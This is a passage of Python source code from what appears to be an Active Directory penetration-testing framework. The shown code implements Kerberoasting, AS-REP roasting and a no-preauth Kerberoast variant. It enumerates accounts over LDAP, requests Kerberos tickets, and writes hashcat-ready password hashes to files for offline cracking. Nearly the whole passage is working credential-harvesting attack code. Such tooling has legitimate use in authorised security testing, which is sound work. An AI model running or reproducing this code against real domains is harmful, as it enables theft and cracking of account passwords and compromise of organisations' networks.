                if user_account_control & _UF_ACCOUNTDISABLE:
                    continue
                sam = str(
                    self._first_attribute_value(mapping, "sAMAccountName") or ""
                ).strip()
                if not sam:
                    continue
                object_classes = [
                    str(value).strip().lower()
                    for value in self._attribute_values(mapping, "objectClass")
                    if str(value).strip()
                ]
                # Defence in depth behind the server-side filter above, on the
                # objectClass this search already asks for: a directory that
                # answers the negation loosely must still not get a ticket
                # requested for an account whose password it generates itself.
                if password_is_ad_managed(
                    AccountSignals(object_classes=tuple(object_classes))
                ):
                    continue
                collected.append(
                    {
                        "sAMAccountName": sam,
                        "objectClass": object_classes,
                    }
                )
                if identifier_sink is not None:
                    ids = tuple(
                        str(value).strip()
                        for key in ("employeeID", "employeeNumber")
                        for value in self._attribute_values(mapping, key)
                        if str(value).strip()
                    )
                    if ids:
                        try:
                            identifier_sink(sam, ids)
                        except Exception as sink_exc:  # noqa: BLE001 — the sink is best-effort
                            telemetry.capture_exception(sink_exc)
                            print_exception(exception=sink_exc)
            # Raw vs filtered counts disambiguate an intermittent "0 SPN users":
            # 0 raw on a completed search => no SPN-bearing account (or the
            # search raced); raw>0 collected=0 => all hits disabled / sAM-less.
            print_info_debug(
                "[kerberoast] LDAP SPN enumeration for "
                f"{mark_sensitive(str(domain), 'domain')}: "
                f"raw_entries={raw_entry_count} candidates={len(collected)}"
            )
            return collected

        auth_domain_data = (
            domains_data.get(auth_domain, {}) if isinstance(domains_data, dict) else {}
        )
        auth_kdc = str(auth_domain_data.get("pdc") or "").strip() or None
        try:
            entries, _used_ldaps = execute_with_ldap_fallback(
                operation_name="kerberoast",
                target_domain=domain,
                dc_address=dc_address,
                callback=_collect,
                username=username,
                password=password,
                use_kerberos=True,
                prefer_ldaps=True,
                kerberos_target_hostname=endpoints.kerberos_target_hostname,
                allow_password_fallback_on_kerberos_failure=False,
                auth_domain=auth_domain,
                auth_kdc=auth_kdc,
            )
        except Exception as exc:
            telemetry.capture_exception(exc)
            print_exception(exception=exc)
            print_error(
                f"LDAP enumeration failed while preparing Kerberoast on "
                f"{mark_sensitive(domain, 'domain')}."
            )
            return []
        if not entries:
            print_warning("No SPN-bearing users found in directory.")
            return []

        target_usernames: list[str] = []
        for entry in entries:
            sam = str(entry.get("sAMAccountName") or "").strip()
            if sam:
                target_usernames.append(sam)

        if not target_usernames:
            print_warning("No usable SPN-bearing usernames after filtering.")
            return []

        # Narrow to the requested target set when a usersfile is supplied
        # (an attack-path step targeting ONE principal). The LDAP enum stays
        # authoritative — it applies the disabled-account filter and proves the
        # account actually bears an SPN — so we INTERSECT the requested set with
        # the enum rather than roasting the file blindly. When no usersfile is
        # given (the standalone domain-wide command), roast every enumerated SPN
        # user unchanged.
        requested = self._read_target_lines(usersfile) if usersfile else []
        if requested:
            enum_count = len(target_usernames)
            requested_keys = {
                key for entry in requested if (key := self._normalize_sam_key(entry))
            }
            narrowed = [
                sam
                for sam in target_usernames
                if self._normalize_sam_key(sam) in requested_keys
            ]
            print_info_debug(
                "kerberoast target-narrowing: "
                f"enum={enum_count} requested={len(requested_keys)} "
                f"narrowed={len(narrowed)} "
                f"targets={[mark_sensitive(sam, 'user') for sam in narrowed]}"
            )
            if not narrowed:
                # The requested principal is not in the SPN enumeration (no
                # kerberoastable SPN, or disabled). Do NOT fall back to
                # roast-all and never roast a different principal — honour the
                # target and return empty so the step fails honestly.
                requested_display = ", ".join(
                    mark_sensitive(entry, "user") for entry in requested
                )
                print_warning(
                    f"Kerberoast target(s) {requested_display} have no kerberoastable "
                    "SPN in the directory (not enumerable / disabled); nothing to roast."
                )
                return []
            target_usernames = narrowed

        print_info_verbose(
            f"Requesting service tickets for {len(target_usernames)} user(s)..."
        )

        # Build KerberosConfig.  Priority: NT hash > password.
        nt_hash: Optional[str] = None
        if hashes:
            hash_text = str(hashes).strip()
            if ":" in hash_text:
                _, nt_hash = hash_text.split(":", 1)
            else:
                nt_hash = hash_text

        krb_config = KerberosConfig(
            domain=auth_domain,
            kdc_ip=pdc,  # target domain KDC (for TGS-REQ referral target)
            username=username,
            password=password if not nt_hash else None,
            nt_hash=nt_hash or None,
            etypes=[18, 17, 23] if (not nt_hash) else None,
            auth_kdc_ip=auth_kdc,
        )

        try:
            roast_results = run_async_sync(
                kerberoast_users(
                    krb_config,
                    target_usernames,
                    target_domain=domain,
                )
            )
        except KerberosClockSkewError as exc:
            telemetry.capture_exception(exc)
            print_exception(exception=exc)
            print_error(
                "Clock skew too large between this host and the KDC. "
                "Synchronise the clock and retry."
            )
            return []
        except KerberosTransportError as exc:
            telemetry.capture_exception(exc)
            print_exception(exception=exc)
            print_error(
                f"Kerberos transport error during Kerberoasting on "
                f"{mark_sensitive(domain, 'domain')}."
            )
            return []
        except Exception as exc:
            telemetry.capture_exception(exc)
            print_exception(exception=exc)
            print_error(
                f"Unexpected error during Kerberoasting on "
                f"{mark_sensitive(domain, 'domain')}."
            )
            return []

        lines_to_write: list[str] = []
        hashes_list: list[KerberoastHash] = []
        table_rows: list[tuple[str, str, str, str]] = []
        revoked_count = 0
        other_skip_count = 0
        no_hash_count = 0
        for sam, hash_line, err in roast_results:
            user_display = mark_sensitive(sam, "user")
            if err is not None and not hash_line:
                err_text = str(err)
                low = err_text.lower()
                if "revoked" in low or "kdc_err_client_revoked" in low:
                    revoked_count += 1
                    table_rows.append(
                        (
                            user_display,
                            "[dim]disabled[/dim]",
                            "—",
                            "account disabled or locked",
                        )
                    )
                else:
                    other_skip_count += 1
                    print_info_verbose(f"[skip] {user_display}: {err_text}")
                    table_rows.append(
                        (user_display, "[yellow]skipped[/yellow]", "—", err_text[:80])
                    )
                continue
            if not hash_line:
                no_hash_count += 1
                table_rows.append(
                    (
                        user_display,
                        "[yellow]no hash[/yellow]",
                        "—",
                        "no TGS material returned",
                    )
                )
                continue
            hashes_list.append(KerberoastHash(username=sam, hash_value=hash_line))
            lines_to_write.append(hash_line)
            etype_label = _extract_etype(hash_line)
            styled = _styled_etype(etype_label)
            print_success(f"  └─ {user_display}  ({styled})  →  hashcat-ready")
            table_rows.append(
                (
                    user_display,
                    "[green]hash[/green]",
                    etype_label,
                    "service ticket retrieved",
                )
            )

        # Only materialize the hashfile when there is at least one hash. A
        # zero-hash roast must NOT create a 0-byte file: downstream cracking
        # guards on file presence, and an empty hashfile makes hashcat exit
        # with "hashfile is empty or corrupt" (RC 255).
        self._write_hash_lines(output_file, lines_to_write)

        skipped_total = revoked_count + other_skip_count + no_hash_count
        if skipped_total and not is_verbose_mode():
            parts: list[str] = []
            if revoked_count:
                parts.append(f"{revoked_count} disabled/revoked")
            if no_hash_count:
                parts.append(f"{no_hash_count} no TGS")
            if other_skip_count:
                parts.append(f"{other_skip_count} other")
            print_info(
                f"  [dim]{skipped_total} users skipped: "
                f"{' · '.join(parts)}  (run with --verbose for full table)[/dim]"
            )
        elif is_verbose_mode():
            _render_roast_summary(title="Kerberoast Results", rows=table_rows)
        _render_etype_advisory(
            [k for h in lines_to_write if (k := _extract_etype_key(h))],
            roast_type="kerberoast",
        )

        print_info_debug(
            "[kerberoast] Native kerbad path: "
            f"target_domain={mark_sensitive(domain, 'domain')} "
            f"auth_domain={mark_sensitive(auth_domain, 'domain')} "
            f"entries={len(entries)} hashes={len(hashes_list)}"
        )
        return hashes_list

    # Backwards-compatible alias for the previous private name.
    _kerberoast_cross_domain_via_ldap = _kerberoast_via_ldap

    @staticmethod
    def _attribute_values(
        mapping: dict[object, object], attribute: str
    ) -> list[object]:
        """Return one attribute as a stable list from an ldap3 mapping."""
        for key, value in mapping.items():
            if str(key).casefold() != str(attribute).casefold():
                continue
            if isinstance(value, (list, tuple, set)):
                return list(value)
            return [value]
        return []

    @classmethod
    def _first_attribute_value(
        cls, mapping: dict[object, object], attribute: str
    ) -> object | None:
        """Return the first value for one attribute from an ldap3 mapping."""
        values = cls._attribute_values(mapping, attribute)
        return values[0] if values else None

    @staticmethod
    def _normalize_sam_key(value: str) -> str:
        """Reduce a roast-target entry to a bare, case-folded sAMAccountName.

        AD sAMAccountNames are case-insensitive, and a usersfile entry may be a
        bare name (``jon.snow``), a UPN (``jon.snow@north.local``), or a
        down-level logon name (``NORTH\\jon.snow``). All three must match the
        same directory account, so strip any realm/UPN suffix or domain prefix
        and case-fold what remains before comparing.
        """
        text = str(value or "").strip()
        if not text:
            return ""
        if "@" in text:
            text = text.split("@", 1)[0]
        if "\\" in text:
            text = text.rsplit("\\", 1)[-1]
        return text.strip().casefold()

    def asreproast(
        self,
        domain: str,
        pdc: str,
        *,
        username: Optional[str] = None,
        password: Optional[str] = None,
        hashes: Optional[str] = None,
        auth_domain: Optional[str] = None,
        usersfile: Optional[Path] = None,
        workspace_dir: str = "",
        domains_data: dict | None = None,
        sync_clock: Callable[[str], Any] | None = None,
        output_file: Optional[Path] = None,
        scan_id: Optional[str] = None,
        timeout: int = 300,  # noqa: ARG002 — kept for back-compat; native path manages its own timeouts.
    ) -> List[ASREPHash]:
        """Perform AS-REP Roasting natively via kerbad (no impacket scripts).

        Two modes:
            * Authenticated — LDAP-enumerated users with ``DONT_REQUIRE_PREAUTH``.
            * Unauthenticated — usernames from a wordlist file.

        Args:
            domain: Target domain.
            pdc: Primary Domain Controller for ``domain``.
            username: sAMAccountName for authenticated mode (optional).
            password: Plaintext password for authenticated mode (optional).
            hashes: NTLM hashes for authenticated mode (optional).
            auth_domain: Domain the credential belongs to.  Defaults to ``domain``.
            usersfile: User wordlist (required for unauthenticated mode).
            workspace_dir: Workspace root directory for environment preparation.
            domains_data: Per-domain configuration mapping.
            sync_clock: Optional hook to sync clock with the PDC.
            output_file: Optional file where hashcat lines are written.
            scan_id: Optional scan identifier for progress emission.
            timeout: Legacy parameter, ignored.

        Returns:
            List of :class:`ASREPHash` entries (hashcat ``$krb5asrep$`` lines).

        Raises:
            ValueError: If neither credentials nor usersfile provided.
        """
        self.parent._emit_progress(
            scan_id=scan_id,
            phase="asreproasting",
            progress=0.0,
            message=f"Starting AS-REP Roasting attack on {domain}",
        )

        is_authenticated = bool(username and password)
        is_unauthenticated = bool(usersfile)

        if not is_authenticated and not is_unauthenticated:
            raise ValueError(
                "Either credentials (username + password) or usersfile must be provided for AS-REP Roasting"
            )

        normalized_auth_domain = str(auth_domain or domain).strip() or domain
        marked_domain = mark_sensitive(domain, "domain")
        marked_pdc = mark_sensitive(str(pdc), "ip")
        mode_label = (
            "authenticated · LDAP candidates"
            if is_authenticated
            else "unauthenticated · wordlist"
        )
        print_info_verbose(
            f"AS-REP Roast · KDC {marked_pdc} · {mode_label}"
        )

        self.logger.info(
            "Executing AS-REP Roasting attack",
            extra={
                "domain": domain,
                "pdc": pdc,
                "mode": "authenticated" if is_authenticated else "unauthenticated",
                "has_usersfile": is_unauthenticated,
                "engine": "kerbad_native",
            },
        )

        if is_authenticated:
            print_info_verbose("Sending AS-REQ without preauth for each candidate...")
            hashes_list = self._asreproast_authenticated_via_ldap(
                domain=domain,
                pdc=pdc,
                username=str(username or ""),
                password=password,
                hashes=hashes,
                auth_domain=normalized_auth_domain,
                output_file=output_file,
                workspace_dir=workspace_dir,
                domains_data=domains_data,
                sync_clock=sync_clock,
            )
        else:
            print_info_verbose("Sending AS-REQ without preauth from wordlist...")
            hashes_list = self._asreproast_from_usersfile(
                domain=domain,
                pdc=pdc,
                usersfile=usersfile,
                output_file=output_file,
            )

        self.logger.info(
            f"AS-REP Roasting completed: {len(hashes_list)} hash(es) extracted",
            extra={"domain": domain, "count": len(hashes_list)},
        )

        self.parent._emit_progress(
            scan_id=scan_id,
            phase="asreproasting",
            progress=1.0,
            message=f"AS-REP Roasting completed: {len(hashes_list)} hash(es) found",
        )

        if hashes_list:
            print_success(
                f"Recovered {len(hashes_list)} AS-REP hash(es) for {marked_domain}."
            )
        else:
            print_warning(f"No AS-REP hashes recovered for {marked_domain}.")

        return hashes_list

    @requires_auth(AuthMode.UNAUTHENTICATED)
    def kerberoast_no_preauth(
        self,
        domain: str,
        pdc: str,
        *,
        no_preauth_username: str,
        usersfile: Path,
        output_file: Optional[Path] = None,
        scan_id: Optional[str] = None,
    ) -> List[KerberoastHash]:
        """Request TGS material using a no-preauth account as the primitive.

        Uses kerbad to obtain a TGT (with nopreauth credential type) then
        requests TGS tickets for each target username.
        """
        self.parent._emit_progress(
            scan_id=scan_id,
            phase="kerberoasting_no_preauth",
            progress=0.0,
            message=f"Starting no-preauth Kerberoast attack on {domain}",
        )

        target_lines = self._read_target_lines(usersfile)
        hashes_list: list[KerberoastHash] = []
        lines_to_write: list[str] = []

        filtered = [
            t for t in target_lines if t.lower() != "krbtgt" and not t.endswith("$")
        ]

        if filtered:
            try:
                krb_config = KerberosConfig(
                    domain=domain,
                    kdc_ip=pdc,
                    username=no_preauth_username,
                    password="",  # empty password triggers nopreauth in some kerbad builds
                )
                roast_results = run_async_sync(kerberoast_users(krb_config, filtered))
                for sam, hash_line, err in roast_results:
                    if err is not None or not hash_line:
                        continue
                    hashes_list.append(
                        KerberoastHash(username=sam, hash_value=hash_line)
                    )
                    lines_to_write.append(hash_line)
            except KerberosTransportError as exc:
                telemetry.capture_exception(exc)
                print_exception(exception=exc)
                self.logger.error(
                    "kerbad no-preauth kerberoast failed",
                    extra={"domain": domain},
                )
            except Exception as exc:
                telemetry.capture_exception(exc)
                print_exception(exception=exc)
                self.logger.exception(
                    "Unexpected error in no-preauth kerberoast",
                    extra={"domain": domain},
                )

        self._write_hash_lines(output_file, lines_to_write)
        self.parent._emit_progress(
            scan_id=scan_id,
            phase="kerberoasting_no_preauth",
            progress=1.0,
            message=f"No-preauth Kerberoast completed: {len(hashes_list)} hash(es) found",
        )
        return hashes_list

    def _prepare_roasting_kerberos_environment(
        self,
        *,
        operation_name: str,
        target_domain: str,
        workspace_dir: str,
        username: str,
        user_domain: str,
        credential: Optional[str],
        dc_ip: str,
        domains_data: object,
        sync_clock: Optional[Callable[[str], bool]],
    ) -> bool:
        """Prepare Kerberos workspace state for one native roasting operation."""
        return prepare_kerberos_ldap_environment(
            operation_name=operation_name,
            target_domain=target_domain,
            workspace_dir=workspace_dir,
            username=username,
            user_domain=user_domain,
            credential=credential,
            dc_ip=dc_ip,
            domains_data=domains_data,
            sync_clock=sync_clock,
        )

    def _write_hash_lines(
        self, output_file: Optional[Path], lines_to_write: list[str]
    ) -> None:
        """Write one hash per line when an output file is requested.

        A zero-hash roast must NOT create a 0-byte file: downstream cracking
        guards on file presence, and an empty hashfile makes hashcat exit with
        "hashfile is empty or corrupt" (RC 255). When there are no hashes we
        write nothing, so the absent file signals "no hashes" to the caller.
        """
        if output_file is None:
            return
        if not lines_to_write:
            return
        output_file.parent.mkdir(parents=True, exist_ok=True)
        output_file.write_text(
            "".join(f"{line}\n" for line in lines_to_write),
            encoding="utf-8",
        )

    def _read_target_lines(self, usersfile: Optional[Path]) -> list[str]:
        """Read a plain text target file into normalized non-empty entries."""
        if usersfile is None or not usersfile.exists():
            return []
        try:
            content = usersfile.read_text(encoding="utf-8", errors="ignore")
        except OSError as exc:
            telemetry.capture_exception(exc)
            print_exception(exception=exc)
            self.logger.exception("Failed to read roasting targets from users file")
            return []
        return [line.strip() for line in content.splitlines() if line.strip()]

    def _asreproast_authenticated_via_ldap(
        self,
        *,
        domain: str,
        pdc: str,
        username: str,
        password: Optional[str],
        hashes: Optional[str],
        auth_domain: str,
        output_file: Optional[Path],
        workspace_dir: str = "",
        domains_data: dict | None = None,
        sync_clock: Callable[[str], Any] | None = None,
    ) -> List[ASREPHash]:
        """Enumerate UF_DONT_REQUIRE_PREAUTH users over LDAP and request AS-REPs via kerbad."""
        domains_data_obj: object = domains_data or {}
        workspace_root = str(workspace_dir or "").strip()
        sync_clock_fn = sync_clock

        kerberos_ready = self._prepare_roasting_kerberos_environment(
            operation_name="authenticated asreproast",
            target_domain=domain,
            workspace_dir=workspace_root,
            username=username,
            user_domain=auth_domain,
            credential=password or hashes,
            dc_ip=pdc,
            domains_data=domains_data_obj,
            sync_clock=sync_clock_fn,
        )
        if not kerberos_ready:
            return []

        domains_data = domains_data_obj if isinstance(domains_data_obj, dict) else {}
        domain_data = (
            domains_data.get(domain, {}) if isinstance(domains_data, dict) else {}
        )
        endpoints = resolve_ldap_target_endpoints(
            target_domain=domain,
            domain_data={**domain_data, "pdc": pdc or domain_data.get("pdc")},
            kerberos_ready=True,
        )
        dc_address = str(pdc or endpoints.dc_address or "").strip()
        if not dc_address:
            return []

        search_filter = (
            f"(&(UserAccountControl:1.2.840.113556.1.4.803:={_UF_DONT_REQUIRE_PREAUTH})"
            f"(!(UserAccountControl:1.2.840.113556.1.4.803:={_UF_ACCOUNTDISABLE}))"
            "(!(objectCategory=computer)))"
        )

        def _collect(connection: Any) -> list[str]:
            search_base = ",".join(
                f"DC={label}" for label in str(domain).split(".") if label.strip()
            )
            connection.search(
                search_base=search_base,
                search_filter=search_filter,
                attributes=["sAMAccountName"],
                search_scope="SUBTREE",
                paged_size=1000,
            )
            if not isinstance(connection.entries, list):
                # Search did not yield a list of entries — distinct from an
                # empty result. Logged so an intermittent "0 candidates" can be
                # told apart from a genuinely empty directory next time.
                print_info_debug(
                    "[asreproast] LDAP enumeration returned no entries object "
                    f"(type={type(connection.entries).__name__}) for "
                    f"{mark_sensitive(str(domain), 'domain')}"
                )
                return []
            raw_entry_count = len(connection.entries)
            usernames: list[str] = []
            for entry in connection.entries:
                raw_mapping = entry.entry_attributes_as_dict
                mapping = raw_mapping if isinstance(raw_mapping, dict) else {}
                sam = str(
                    self._first_attribute_value(mapping, "sAMAccountName") or ""
                ).strip()
                if sam:
                    usernames.append(sam)
            # Raw vs filtered counts disambiguate the "0 AS-REP candidates"
            # outcomes: 0 raw on a completed search => directory has no
            # DONT_REQ_PREAUTH account (or the search raced); raw>0 filtered to
            # 0 => every hit lacked sAMAccountName.
            print_info_debug(
                "[asreproast] LDAP DONT_REQ_PREAUTH enumeration for "
                f"{mark_sensitive(str(domain), 'domain')}: "
                f"raw_entries={raw_entry_count} candidates={len(usernames)}"
            )
            return usernames

        candidates, _used_ldaps = execute_with_ldap_fallback(
            operation_name="authenticated asreproast",
            target_domain=domain,
            dc_address=dc_address,
            callback=_collect,
            username=username,
            password=password,
            use_kerberos=True,
            prefer_ldaps=True,
            kerberos_target_hostname=endpoints.kerberos_target_hostname,
            allow_password_fallback_on_kerberos_failure=False,
        )
        if not candidates:
            return []
        return self._collect_asrep_hashes_for_users(
            domain=domain,
            pdc=pdc,
            usernames=candidates,
            output_file=output_file,
        )

    def _asreproast_from_usersfile(
        self,
        *,
        domain: str,
        pdc: str,
        usersfile: Optional[Path],
        output_file: Optional[Path],
    ) -> List[ASREPHash]:
        """Attempt AS-REP roasting directly from a user wordlist."""
        return self._collect_asrep_hashes_for_users(
            domain=domain,
            pdc=pdc,
            usernames=self._read_target_lines(usersfile),
            output_file=output_file,
        )

    def _collect_asrep_hashes_for_users(
        self,
        *,
        domain: str,
        pdc: str,
        usernames: list[str],
        output_file: Optional[Path],
    ) -> List[ASREPHash]:
        """Request AS-REPs for a list of candidate usernames via kerbad.

        kerbad's ``asreproast`` generator sends an AS-REQ without pre-auth for
        each username and returns the hash formatted as hashcat 18200.

        Hashcat format (kerbad TGTTicket2hashcat): RC4
            ``$krb5asrep$23$<user>@<DOMAIN>:<checksum>$<ciphertext>`` (18200),
            AES ``$krb5asrep$<17|18>$<user>$<DOMAIN>$<checksum>$<ciphertext>``
            (32100/32200).
        """
        filtered = [
            u
            for u in (str(u or "").strip() for u in usernames)
            if u and not u.endswith("$")
        ]
        if not filtered:
            return []

        try:
            roast_results = run_async_sync(asreproast_users(pdc, domain, filtered))
        except KerberosTransportError as exc:
            telemetry.capture_exception(exc)
            print_exception(exception=exc)
            print_error(
                f"Kerberos transport error during AS-REP roasting on "
                f"{mark_sensitive(domain, 'domain')}."
            )
            return []
        except Exception as exc:
            telemetry.capture_exception(exc)
            print_exception(exception=exc)
            print_error(
                f"Unexpected error during AS-REP roasting on "
                f"{mark_sensitive(domain, 'domain')}."
            )
            return []

        lines_to_write: list[str] = []
        hashes_list: list[ASREPHash] = []
        table_rows: list[tuple[str, str, str, str]] = []
        preauth_count = 0
        revoked_count = 0
        other_skip_count = 0
        for username, hash_line, err in roast_results:
            user_display = mark_sensitive(username, "user")
            if err is not None and not hash_line:
                err_text = str(err)
                low = err_text.lower()
                if "preauth" in low or "kdc_err_preauth_required" in low:
                    preauth_count += 1
                    table_rows.append(
                        (
                            user_display,
                            "[yellow]preauth required[/yellow]",
                            "—",
                            "account enforces preauth",
                        )
                    )
                elif "revoked" in low or "kdc_err_client_revoked" in low:
                    revoked_count += 1
                    table_rows.append(
                        (
                            user_display,
                            "[dim]disabled[/dim]",
                            "—",
                            "account disabled or locked",
                        )
                    )
                else:
                    other_skip_count += 1
                    print_info_verbose(f"[skip] {user_display}: {err_text}")
                    table_rows.append(
                        (user_display, "[yellow]skipped[/yellow]", "—", err_text[:80])
                    )
                continue
            if not hash_line:
                other_skip_count += 1
                table_rows.append(
                    (
                        user_display,
                        "[yellow]no hash[/yellow]",
                        "—",
                        "no AS-REP returned",
                    )
                )
                continue
            hashes_list.append(ASREPHash(username=username, hash_value=hash_line))
            lines_to_write.append(hash_line)
            etype_label = _extract_etype(hash_line)
            styled = _styled_etype(etype_label)
            print_success(f"  └─ {user_display}  ({styled})  →  hashcat-ready")
            table_rows.append(
                (user_display, "[green]hash[/green]", etype_label, "AS-REP retrieved")
            )

        self._write_hash_lines(output_file, lines_to_write)

        skipped_total = preauth_count + revoked_count + other_skip_count
        if skipped_total and not is_verbose_mode():
            parts: list[str] = []
            if preauth_count:
                parts.append(f"{preauth_count} preauth-enforced")
            if revoked_count:
                parts.append(f"{revoked_count} disabled/revoked")
            if other_skip_count:
                parts.append(f"{other_skip_count} other")
            print_info(
                f"  [dim]{skipped_total} users skipped: "
                f"{' · '.join(parts)}  (run with --verbose for full table)[/dim]"
            )
        elif is_verbose_mode():
            _render_roast_summary(title="AS-REP Roast Results", rows=table_rows)

        _render_etype_advisory(
            [k for h in lines_to_write if (k := _extract_etype_key(h))],
            roast_type="asreproast",
        )
        return hashes_list
